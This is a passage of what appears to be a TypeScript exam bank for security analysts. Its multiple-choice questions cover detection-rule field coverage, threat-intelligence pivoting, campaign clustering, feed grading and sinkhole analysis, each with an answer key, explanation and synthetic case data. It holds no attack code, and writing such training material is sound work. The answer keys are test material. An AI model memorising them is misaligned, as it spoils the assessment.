    q: 'A data-engineering review finds that 3 of a rule\u2019s 5 selection fields are populated by only 40% of the pipeline\u2019s events. What is the correct conclusion and the right engineering action?',
    options: [
      'The rule is fine — partial field population is normal in telemetry and rules are written to tolerate it',
      'The rule\u2019s effective population is a fraction of its apparent one: AND-ed selections require every field present, so a 40%-populated field caps the rule\u2019s recall at 40% of the events it should match — the correct action is field-availability engineering first (why are 60% of events missing these fields — agent version, source class, parser gap), then rule redesign to optional-field logic if the population cannot be raised',
      'Replace the rule with an OR-ed version — optional fields mean OR logic and the rule will cover everything',
      'The finding indicts the SIEM vendor — escalate the field-population bug to support and wait for the patch',
    ],
    answer: 1,
    explain: 'The data-engineering insight: an AND-ed selection silently intersects with field availability — the rule\u2019s real recall is bounded by its least-populated required field, and "partial population is normal" hides a 60% recall hole. The engineering order is: diagnose the availability (agent version skew, source classes without the fields, parser gaps), then either fix supply or re-shape the rule (tiered logic where fields are optional). Blanking to OR changes the rule\u2019s meaning entirely — OR widens matching in the wrong direction and floods the queue.',
    caseFile: {
      scenario: 'The platform\u2019s field-population audit flags a critical rule for review.',
      artifacts: [
        {
          label: 'Field population audit (synthetic training data)',
          kind: 'other',
          content: [
            'rule "proc_spawn_anomaly": 5 AND-ed fields',
            '  field population: Image 100% · ParentImage 100% · CommandLine 61%',
            '                    IntegrityLevel 40% · SigningEntity 41%',
            'effective recall ceiling: 40% of the events the rule targets',
            'cause analysis: IntegrityLevel/SigningEntity absent from agents < v4.2 (60% of fleet)',
          ].join('\n'),
        },
      ],
    },
  },
]

// ---------------- CTI-401 @ L2/L3 (+5 each) ----------------

const INV_CTI_L2X_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — Intel Pivoting',
    q: 'A report gives one phishing domain and the actor\u2019s last campaign ran 6 months ago. Which pivot path finds the CURRENT infrastructure, and why does it work?',
    options: [
      'Passive DNS on the known domain only — the historical records will include the current IPs',
      'Pivot through registration pattern: WHOIS records for the known domain (registrar, registrant email pattern, name servers) become search keys against newly-registered domains — the actor\u2019s operational infrastructure rotates faster than their registration habits, so a shared nameserver pair or a distinctive registrant pattern often outlives the 6-month gap and surfaces the current staging domains. Then passive-DNS those',
      'Search the malware\u2019s hash on a sandbox service — the same sample will be re-uploaded and its C2 extracted',
      'Ask the ISAC for the actor\u2019s current IOCs — community sharing is the fastest accurate source',
    ],
    answer: 1,
    explain: 'The pivot logic: infrastructure ROTATES (domains, IPs) faster than OPERATIONAL HABITS (registrar choice, nameserver pairs, registrant patterns) — so the durable pivot is the registration-layer fingerprint, which survives half-year gaps while the malware infrastructure changes. Passive-DNS on the old domain finds only history; the sandbox re-upload assumes the actor reuses samples; the ISAC share is real but is exactly the "someone else\u2019s research" that this analyst\u2019s pivot should pre-empt.',
    caseFile: {
      scenario: 'You have one intel anchor: phishing-domain "loan-srv-verify.net" from last quarter\u2019s campaign report.',
      artifacts: [
        {
          label: 'Anchor intelligence (synthetic training data)',
          kind: 'other',
          content: [
            'domain: loan-srv-verify.net  registered 214 days ago',
            '  registrar: nicreg-pro  ·  nameservers: ns1.dnsbox-pro.net, ns2.dnsbox-pro.net',
            '  registrant email pattern: jfoster + 4-digit string @privatemail (privacy-shielded)',
            'actor TTPs (last report): AiTM phishing, credential harvesting, no malware',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Campaign Analysis',
    q: 'Two intrusions, 8 months apart, share TTPs but not infrastructure. Which analytic conclusion is defensible, and what does the shared TTP set actually establish?',
    options: [
      'Same actor — shared TTPs are attribution evidence, and 8 months of infrastructure rotation is expected',
      'Shared TTPs establish INTERESTING SIMILARITY, not identity: tradecraft overlap can mean same actor, shared tooling, or same training lineage, and 8 months of fully distinct infrastructure raises the cost of the same-actor claim. The defensible conclusion is a CLUSTER (working name) with the shared TTP set as its defining evidence, tracking both intrusions under it until a distinguishing or uniting artifact (shared reg pattern, common malware build, reused credential trade) decides',
      'Different actors — distinct infrastructure proves distinct operators, since actors reuse infrastructure',
      'Inconclusive by definition — TTPs can never support clustering without infrastructure overlap',
    ],
    answer: 1,
    explain: 'Campaign clustering discipline: TTPs cluster activity (shared tradecraft = worth tracking together), but attribution needs a stronger artifact, because tooling is shared and training lineages replicate craft across distinct actors. The honest product is the cluster with its defining evidence stated — and the explicit note about what would promote (merge into attribution) or demote (split the cluster) it. Calling it "same actor" over-trades evidence; "different actors" invents an infra-reuse rule that criminal ecosystems do not follow.',
    caseFile: {
      scenario: 'The sector ISAC asks whether the two intrusions your team saw belong to one actor.',
      artifacts: [
        {
          label: 'Intrusion comparison (synthetic training data)',
          kind: 'other',
          content: [
            'intrusion A (Q1): AiTM proxy, Evilginx-family kit, credential harvesting, no persistence',
            'intrusion B (Q3): AiTM proxy, Evilginx-family kit, credential harvesting, no persistence',
            'infrastructure overlap: none (distinct registrars, distinct ASN classes, distinct cert patterns)',
            'victims: A = payroll-adjacent staff, B = treasury-adjacent staff (same org type)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Feed Grading',
    q: 'A feed shows 99.9% "fire rate" on submitted indicators. What does that number actually measure, and what is the missing quality dimension?',
    options: [
      'It measures feed quality — a 99.9% fire rate proves the feed\u2019s indicators are accurate',
      'It measures DETECTION VALIDATION BIAS (self-fulfilling confirmation): the fire rate counts indicators that fired in your estate, but firing proves PRESENCE in your logs, not MALICE — and a feed whose indicators mostly fire on noise (or on indicators harvested FROM your own environment and resubmitted) inflates the number. The missing dimension is PRECISION after disposition — what fraction of fires a human analyst confirmed as malicious — which requires closed-loop feedback, not the fire rate alone',
      'It measures coverage — a high fire rate proves the feed matches your environment\u2019s adversary set',
      'It measures speed — 99.9% of indicators fired within the SLA window, which is the feed\u2019s key value',
    ],
    answer: 1,
    explain: 'Fire-rate grading without disposition is the feed-quality trap: firing is a LOG correlation, and the metric inflates under self-confirmation (environment-sourced indicators resubmitted), noise-class indicators, and unverified automatch. The grade that matters is precision-after-triage: confirmed-malicious fires / all fires, computed from analyst dispositions fed back into the grading. That closed loop is the "missing dimension" — and it is workflow, not a number the feed can self-report.',
    caseFile: {
      scenario: 'The annual feed-renewal decision needs a quality argument. The vendor slide shows 99.9% fire rate.',
      artifacts: [
        {
          label: 'Feed performance data (synthetic training data)',
          kind: 'other',
          content: [
            'feed "NetWatch-Elite": 12,400 indicators submitted to date',
            'fired: 12,387 (99.9%)  ·  fire types: endpoint-hash match 71%, network-ip 29%',
            'analyst dispositions of fires (sampled): malicious 8%, benign/sweep-noise 61%, unknown 31%',
            'indicator provenance: 22% of the feed\u2019s IPs first OBSERVED in our own outbound logs',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Operationalization',
    q: 'Intel reports a new AiTM kit. The detection asks: what is the correct operationalization for a domain-based feed when the kit rotates domains hourly?',
    options: [
      'Block-list the reported domains — the feed updates hourly and the SOC\u2019s proxy sync is 15 minutes; the window is acceptable',
      'The domain IOC decays in ~1 hour, so domain-blocking is the wrong unit: the durable operationalizations are (a) a page-content/brand-impersonation detection (the kit\u2019s template is stable across rotation — the login page\u2019s structure and asset fingerprints change slowly), (b) alerting on credential-submission POSTs to newly-registered domains from your user base, and (c) hardening the SESSION side (device-bound tokens) that the kit harvests. The domain list stays as a fast-decaying tactical layer, not the program',
      'Request deeper intel — the report lacks the actor\u2019s registrar pattern, without which no operationalization is possible',
      'User-awareness training on URL inspection — the durable control for rotating-domain phishing is the human layer',
    ],
    answer: 1,
    explain: 'Operationalization craft: match the detection\u2019s time-constant to the indicator\u2019s decay rate — hourly-rotating domains cannot anchor an hourly-sync blocklist (the window equals the indicator\u2019s lifetime), while the kit\u2019s STABLE artifacts (page template, asset fingerprint, the POST-to-new-domain behavioral pattern) and the SESSION-side hardening decay on completely different (slower) clocks. The domain list remains useful as tactical garnish. Training is a real layer but is not the intelligence product\u2019s operationalization.',
    caseFile: {
      scenario: 'The vendor report: the new kit rotates phishing domains hourly and harvests session cookies.',
      artifacts: [
        {
          label: 'Report extract (synthetic training data)',
          kind: 'other',
          content: [
            'kit "PhishFarm-v4": domain rotation ~1h, ~200 domains/day observed',
            '              template: bank-brand login clone, asset fingerprint stable v3→v4',
            '              harvest: session cookies + credentials, POST to rotating domain',
            'feed offers: hourly domain IOC list',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Intel Pivoting',
    q: 'The malware analysis of one sample yields C2 domains but no registration overlap with the actor\u2019s known set. Which next pivot follows the evidence, given the C2 domains\u2019 WHOIS below?',
    options: [
      'Conclude the sample belongs to a different actor — no registration overlap is disproof of cluster membership',
      'Pivot on the C2 domains\u2019 SHARED INFRASTRUCTURE detail: both use the same bulletproof hoster AND the same TLS certificate issuer/serial pattern — a shared hosting+cert footprint is an infrastructure-level actor fingerprint that can be searched (cert transparency logs) to enumerate the actor\u2019s other domains even when registration data is privacy-shielded or deliberately varied. The absence of registrant overlap says the actor varies REGISTRATION, not HOSTING — so the hosting layer is where the pivot lives',
      'Abandon the pivot — privacy-shielded registration makes the actor\u2019s infrastructure untraceable',
      'Pivot on the malware\u2019s compile timestamps — build-time patterns are the standard actor identifier when registration fails',
    ],
    answer: 1,
    explain: 'The pivot logic follows the EVIDENCE\u2019S own gradient: when registration data is deliberately varied (privacy shields, different registrars) but hosting and certificate details are accidentally shared, the leaked layer is the pivot — certificate transparency logs are searchable by issuer/serial-pattern and bulletproof hosters have stable IP blocks, giving a domain census the WHOIS trail was built to avoid. Compile timestamps are folklore-grade attribution; concluding "different actor" converts absence of one evidence class into disproof.',
    caseFile: {
      scenario: 'Sample "invoice-2841.exe" from a finance phishing lure: the C2 domains show a distinctive shared pattern.',
      artifacts: [
        {
          label: 'C2 WHOIS + TLS detail (synthetic training data)',
          kind: 'other',
          content: [
            'c2-alpha.net: registrar A (privacy-shielded) · hosted at AS 204999 (bulletproof)',
            'c2-beta.org:  registrar B (privacy-shielded) · hosted at AS 204999 (same hoster)',
            'shared TLS: same intermediate CA, serial pattern 0xA41xxx, reused across both domains',
            'known actor set: 3 domains, different hoster (AS 205001), different cert pattern',
          ].join('\n'),
        },
      ],
    },
  },
]

const INV_CTI_L3X_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — Attribution Support',
    q: 'The evidence set: TTP overlap with a known cluster, one shared registrar account, and malware compiled in a UTC+3 timezone. Which attribution statement is correctly hedged for a leadership product?',
    options: [
      '"High confidence: the actor is the KNOWN CLUSTER" — TTP overlap plus registrar overlap plus timezone alignment are conclusive together',
      '"Moderate confidence: activity is consistent with the KNOWN CLUSTER" — the evidence supports CONSISTENCY (shared tradecraft, shared registrar account — a genuine operational link), while the timezone artifact is weak circumstantial data (build-time UTC offsets are easily faked and reflect tooling defaults more than location). For a leadership product, the confidence language must carry the analytical caveat: attribution of responsibility (a named org) is NOT established, and the product should state what evidence would raise confidence',
      '"Low confidence: attribution is impossible" — timezone artifacts and registrar overlap are too weak to support any attribution claim, so no statement should be made',
      '"The actor operates from UTC+3" — the compile-time timezone is the strongest evidence in the set and anchors the geographic claim',
    ],
    answer: 1,
    explain: 'The senior attribution craft: the product\u2019s confidence language must encode what the evidence ACTUALLY supports — consistency-with-cluster (tradecraft + a real operational link via the registrar account) at moderate confidence, with named-actor attribution explicitly not established. The timezone datum is the classic over-weighted artifact: compilers default to build-host timezone, tooling gets reused, and operators spoof it — so it belongs in the appendix, not the claim. And "impossible" undersells two genuinely strong links that exist in the evidence.',
    caseFile: {
      scenario: 'You must write the attribution paragraph for the quarterly threat-landscape product.',
      artifacts: [
        {
          label: 'Evidence summary (synthetic training data)',
          kind: 'other',
          content: [
            'TTPs: full overlap with cluster "FISHERTIDE" (phishing-first, AiTM, credential trade)',
            'registrar: one account shared by 2 known-cluster domains and 2 new domains',
            'malware build timestamps: UTC+3 offset across 6 builds',
            'cluster FISHERTIDE prior assessment: moderate confidence, unnamed operator',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Campaign Analysis',
    q: 'Three victim organizations report the same credential-harvesting kit. Your assignment: cluster the campaigns and state what unifies them. Which conclusion does the evidence support?',
    options: [
      'One campaign — same kit, three victims, one actor, one operation; report it as a single intrusion set',
      'A campaign CLUSTER unified by the shared kit and tradecraft, with per-victim targeting appearing deliberate but distinct: the kit is the TOOL, the campaigns are the OPERATIONS — each victim\u2019s lure theme, timing and follow-on differentiate them (finance lure vs payroll vs HR), so the honest analysis is "tooling-common cluster, campaign-level relationships undetermined" unless timing or infrastructure links the operations. Clustered ≠ one campaign',
      'Three unrelated campaigns — shared kits are common commodity; each victim was targeted independently and no cluster is warranted',
      'The evidence supports state-sponsored clustering — credential-harvesting kits with multi-sector victims indicate an intelligence-collection mandate',
    ],
    answer: 1,
    explain: 'The analytic distinction the question tests: TOOL vs OPERATION — a shared kit creates a tradecraft-level cluster (worth tracking together, likely shared supply chain or training lineage), while CAMPAIGN identity needs operational linkage (shared timing, infrastructure, lure staging, credential-drop reuse). The correct product clusters all three under the kit\u2019s fingerprint and explicitly leaves the campaign relationship undetermined, because the lure themes DIVERGE (deliberate per-victim targeting looks like one operator but proves nothing alone). One-campaign over-claims; three-unrelated discards the kit linkage; state-sponsorship invents mandate from tooling.',
    caseFile: {
      scenario: 'Sector peers compare notes after a sharing-community meet: same kit, three victims, different lures.',
      artifacts: [
        {
          label: 'Victim comparison (synthetic training data)',
          kind: 'other',
          content: [
            'victim A (bank): lure theme "loan document" · kit hash: X7f...9e2 · Jan 14–16',
            'victim B (manuf): lure "payroll update" · kit hash: X7f...9e2 (identical) · Jan 21–24',
            'victim C (retail): lure "HR policy" · kit hash: X7f...9e2 (identical) · Feb 02–05',
            'C2 per victim: distinct domains, same bulletproof hoster (AS 204999)',
            'credential drops: A → market X, B → market X, C → market Y',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Attribution Support',
    q: 'The sharing community reports the actor\u2019s registration pattern: two-character hyphenated names + a privacy registrar. Your search finds 214 matching domains. What is the correct next analytic step?',
    options: [
      'Report all 214 domains as the actor\u2019s infrastructure — pattern match is sufficient for attribution of infrastructure',
      'VALIDATE the pattern\u2019s selectivity before claiming the set: measure how many OTHER actors\u2019 domains (and random benign registrations) match the same two-character-hyphenated + privacy-registrar pattern — the pattern\u2019s specificity is a base-rate question, and without it the 214 hits may be mostly coincidental matches to a common naming convention. The correct step is computing the pattern\u2019s discriminating power (match rate in known-malicious vs known-benign sets), then treating only the high-specificity subset as candidate infrastructure',
      'Discard the pattern — naming conventions are too weak to support any pivot; visual inspection of the domains is the only path',
      'Escalate the 214 domains to law enforcement — only takedown scale can validate the finding',
    ],
    answer: 1,
    explain: 'The senior analytic discipline: a pattern\u2019s value is its SELECTIVITY, not its existence — two-character hyphenated names plus privacy registration may be a common registration style (especially among bulletproof-hosted operations generally), and the analytic failure is treating pattern-match hits as actor-attribute without measuring the base rate. The correct step is validation against control sets (the community\u2019s other known actor patterns + benign registrations), yielding a probability-weighted candidate list instead of an over-claimed census.',
    caseFile: {
      scenario: 'The community-shared registration pattern returns a larger candidate set than expected.',
      artifacts: [
        {
          label: 'Pattern search results (synthetic training data)',
          kind: 'other',
          content: [
            'pattern: ^[a-z]{2}-[a-z]{2,4}\\.(net|org|com)$ + registrar "privacypro" + NS dnsbox-pro',
            'matches: 214 domains (age: 30–120 days)',
            'base-rate check: same pattern in the benign-new-domains corpus: 3,140 of 1.2M registrations',
            'community-set known-malicious domains matching the full pattern: 38',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Feed Grading',
    q: 'You grade two feeds. Feed A: 60% precision after disposition, 5-minute latency. Feed B: 95% precision, 4-hour latency. The use case is blocking active C2 callbacks. Which is correct, and what does it reveal about feed grading itself?',
    options: [
      'Feed B — precision is the feed-quality kingpin, and 95% beats 60% for any operational use case',
      'For C2 blocking, Feed A wins: the callback window is minutes-scale, so a 4-hour latency misses the operation entirely — the grading insight is that feed quality is USE-CASE-RELATIVE (latency dominates for active blocking, precision dominates for retro-hunt and long-lived infrastructure), so the program should grade feeds per mission and route them accordingly (A to live blocking, B to retro-hunt after incidents) rather than crown one "best"',
      'Feed B — latency can be solved by submitting queries ahead of time, so its precision makes it superior once scheduled',
      'Neither — for C2 blocking the SOC should use only its own endpoint detections; feeds are for hunting',
    ],
    answer: 1,
    explain: 'The grading craft the question tests: quality metrics trade off against mission time-constants — a blocking mission operates at the minute scale where 4-hour latency is disqualifying no matter the precision, while a retro-hunt mission (weeks-scale) prizes precision because it pays in analyst time per false lead. The correct program design grades and routes per use case (the same two feeds both employed, in different pipelines), which is what a single-number "best feed" ranking structurally cannot express.',
    caseFile: {
      scenario: 'The annual feed budget covers one premium slot. The ops lead wants the "best" single feed for C2 blocking.',
      artifacts: [
        {
          label: 'Feed scorecards (synthetic training data)',
          kind: 'other',
          content: [
            'feed A: precision-after-disposition 60% · latency 5 min · coverage: commodity + one APT family',
            'feed B: precision 95% · latency 4 h · coverage: APT-heavy, curated',
            'mission: block active C2 callbacks (window: minutes after first beacon)',
            'secondary mission: retro-hunt after incidents (window: weeks)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Operationalization',
    q: 'The takedown of the actor\u2019s C2 sinkholed the domains. Two weeks later, some of YOUR endpoints start contacting the sinkhole. What is the correct intelligence read, and the product it drives?',
    options: [
      'The endpoints are newly compromised — the sinkhole contact means fresh infections; escalate all as new incidents',
      'These are ORPHANED IMPLANTS: endpoints infected BEFORE the takedown whose malware still runs its beacon loop — the sinkhole (now answering where the C2 used to) makes previously-silent infections suddenly VISIBLE, which is an intelligence gift: the sinkhole\u2019s client census identifies endpoints that were compromised all along. The product: a hunt operation from the sinkhole-contact list (every listed endpoint gets a persistence sweep), plus the estimate of undetected compromise time it implies',
      'A sinkhole misconfiguration — contact to a sinkhole IP is expected DNS behavior and carries no security meaning',
      'The actor is rebuilding on the sinkholed IPs — escalate as C2 resurgence; the contact is the new campaign\u2019s beaconing',
    ],
    answer: 1,
    explain: 'The post-takedown analytic: the sinkhole does not create infections, it EXPOSES them — the beacon loop outlives the C2 it points at, and every client the sinkhole now sees is an endpoint carrying live malware that was silently calling a dead address. The correct products: the immediate hunt (the census is a pre-shelled endpoint list for persistence sweeps) and the strategic estimate (the infection dates pre-date the takedown — undetected dwell time measured, feeding the detection-gap conversation). New-compromise mis-reads the direction of causality; resurgence invents an actor action that takedown infrastructure cannot perform.',
    caseFile: {
      scenario: 'Two weeks post-takedown: the sinkhole operator shares the client list; 9 of your endpoints appear.',
      artifacts: [
        {
          label: 'Sinkhole census (synthetic training data)',
          kind: 'other',
          content: [
            'sinkhole client list: 9 internal IPs, first sinkhole contact 11–14 days post-takedown',
            'beacon pattern per client: fixed 4-hour interval (same as the pre-takedown C2 loop)',
            'EDR history for 3 sampled clients: no alerts pre-takedown, but process telemetry shows',
            '  the implant binary running 22+ days ago (pre-dating the takedown by a week)',
          ].join('\n'),
        },
      ],
    },
  },
]


// balanced exports — deterministic key spread, same contract as the banks
export const INV_MEDIUM_PLUS = balanceCaseSet('v156-medium-plus', INV_MEDIUM_PLUS_RAW)
export const INV_HARD_PLUS = balanceCaseSet('v156-hard-plus', INV_HARD_PLUS_RAW)
export const INV_WIRE_L1 = balanceCaseSet('v156-wire-l1', INV_WIRE_L1_RAW)
export const INV_WIRE_L2X = balanceCaseSet('v156-wire-l2x', INV_WIRE_L2X_RAW)
export const INV_WIRE_L3X = balanceCaseSet('v156-wire-l3x', INV_WIRE_L3X_RAW)
export const INV_CLOUD_L2X = balanceCaseSet('v156-cloud-l2x', INV_CLOUD_L2X_RAW)
export const INV_CLOUD_L3X = balanceCaseSet('v156-cloud-l3x', INV_CLOUD_L3X_RAW)
export const INV_DET_L2X = balanceCaseSet('v156-det-l2x', INV_DET_L2X_RAW)
export const INV_DET_L3X = balanceCaseSet('v156-det-l3x', INV_DET_L3X_RAW)
export const INV_CTI_L2X = balanceCaseSet('v156-cti-l2x', INV_CTI_L2X_RAW)
export const INV_CTI_L3X = balanceCaseSet('v156-cti-l3x', INV_CTI_L3X_RAW)
